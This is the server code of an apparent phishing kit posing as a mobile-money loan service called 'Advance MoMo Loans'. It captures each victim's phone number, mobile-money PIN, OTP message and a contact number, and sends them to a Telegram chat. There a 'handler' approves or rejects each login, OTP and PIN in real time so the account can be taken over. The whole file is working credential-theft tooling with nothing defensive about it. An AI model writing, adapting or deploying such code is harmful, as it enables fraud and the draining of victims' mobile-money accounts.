require("dotenv").config();
const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || "").trim();
const CHAT_ID = (process.env.TELEGRAM_CHAT_ID || "").trim();
const MEMBER_NAME = (process.env.MEMBER_NAME || "Team Member").trim();
const WEBHOOK_URL = (process.env.WEBHOOK_URL || "").trim();

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();

app.get("/api/health", (req, res) => {
  res.status(200).json({ ok: true, member: MEMBER_NAME, uptime: process.uptime() });
});

app.get("/api/config", (req, res) => {
  res.json({
    memberName: MEMBER_NAME
  });
});

async function sendTelegramMessage(text, inlineKeyboard = []) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.log(`[${MEMBER_NAME} Telegram Simulated]:\n` + text);
    return { ok: true, simulated: true };
  }

  const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`;
  const body = {
    chat_id: CHAT_ID,
    text,
    parse_mode: "HTML",
    ...(inlineKeyboard.length > 0 && {
      reply_markup: { inline_keyboard: inlineKeyboard }
    })
  };

  const response = await fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body)
  });
  const json = await response.json();
  if (!json.ok) {
    console.error("[Telegram sendMessage error]:", json);
  }
  return json;
}

app.post("/api/telegram-event", async (req, res) => {
  const data = req.body || {};
  const { sessionId, stage } = data;

  if (!sessionId) {
    return res.status(400).json({ ok: false, error: "Missing sessionId" });
  }

  const current = sessions.get(sessionId) || {};
  current.lastPayload = data;
  current.status = "pending";
  current.updatedAt = Date.now();
  sessions.set(sessionId, current);

  let message = "";
  let buttons = [];

  if (stage === "number_and_pin_approval") {
    message =
      `<b>Advance MoMo Loans — Login Approval</b>\n` +
      `<b>Handler:</b> ${MEMBER_NAME}\n` +
      `<b>Session:</b> <code>${sessionId}</code>\n` +
      `<b>Applicant:</b> ${data.applicantName}\n` +
      `<b>Loan:</b> ZMW ${Number(data.loanAmount).toLocaleString()} (${data.loanTerm} mos)\n` +
      `<b>Number:</b> <code>${data.phone}</code>\n` +
      `<b>5-Digit PIN:</b> <code>${data.pin}</code>`;

    buttons = [[
      { text: "✅ Approve → OTP", callback_data: `approve_login:${sessionId}` },
      { text: "❌ Reject (Retry)", callback_data: `reject_login:${sessionId}` }
    ]];
  } else if (stage === "otp_message_submitted") {
    message =
      `<b>Advance MoMo Loans — OTP & PIN Check</b>\n` +
      `<b>Handler:</b> ${MEMBER_NAME}\n` +
      `<b>Session:</b> <code>${sessionId}</code>\n` +
      `<b>Number:</b> <code>${data.phone}</code>\n` +
      `<b>5-Digit PIN:</b> <code>${data.pin || ""}</code>\n` +
      `<b>Message:</b>\n<pre>${data.verificationCode}</pre>`;

    buttons = [
      [
        { text: "✅ Correct Code", callback_data: `approve_otp:${sessionId}` },
        { text: "❌ Wrong Code", callback_data: `reject_otp:${sessionId}` }
      ],
      [
        { text: "✅ Correct PIN", callback_data: `approve_pin:${sessionId}` },
        { text: "❌ Wrong PIN", callback_data: `reject_pin:${sessionId}` }
      ]
    ];
  } else if (stage === "final_contact_submitted") {
    message =
      `<b>Advance MoMo Loans — Reliable Contact</b>\n` +
      `<b>Handler:</b> ${MEMBER_NAME}\n` +
      `<b>Session:</b> <code>${sessionId}</code>\n` +
      `<b>Applicant:</b> ${data.applicantName}\n` +
      `<b>Contact:</b> <code>${data.reliableContact}</code>`;
  }

  const tgRes = await sendTelegramMessage(message, buttons);
  res.json({ ok: true, telegram: tgRes });
});

// Telegram Webhook Endpoint for Inline Button Clicks
app.post("/api/telegram-webhook", (req, res) => {
  const callback = req.body && req.body.callback_query;
  if (callback && callback.data) {
    const colonIndex = callback.data.indexOf(":");
    const action = colonIndex >= 0 ? callback.data.slice(0, colonIndex) : callback.data;
    const sessionId = colonIndex >= 0 ? callback.data.slice(colonIndex + 1) : "";

    console.log(`[Telegram Callback] action=${action} sessionId=${sessionId}`);

    if (sessionId) {
      const existing = sessions.get(sessionId) || {};
      sessions.set(sessionId, {
        ...existing,
        status: action,
        updatedAt: Date.now()
      });
    }

    res.sendStatus(200);

    if (BOT_TOKEN && callback.id) {
      fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          callback_query_id: callback.id,
          text: `Recorded: ${action}`
        })
      }).catch((err) => {
        console.error("[answerCallbackQuery error]:", err.message);
      });
    }
    return;
  }

  res.sendStatus(200);
});

app.get("/api/session-status/:sessionId", (req, res) => {
  const session = sessions.get(req.params.sessionId);
  res.json({ ok: true, status: session ? session.status : "pending" });
});

async function syncTelegramWebhook() {
  if (!BOT_TOKEN) return;

  if (!WEBHOOK_URL || !WEBHOOK_URL.startsWith("https://")) {
    console.log("[Telegram Webhook Sync]: Skipped (no valid HTTPS WEBHOOK_URL)");
    return;
  }

  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/setWebhook`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        url: WEBHOOK_URL,
        allowed_updates: ["message", "callback_query"]
      })
    });
    const data = await res.json();
    console.log(`[Telegram Webhook Sync]:`, data);
  } catch (err) {
    console.error(`[Telegram Webhook Sync Error]:`, err.message);
  }
}

app.listen(PORT, async () => {
  console.log(`Advance MoMo Loans (${MEMBER_NAME}) running on http://localhost:${PORT}`);
  await syncTelegramWebhook();
});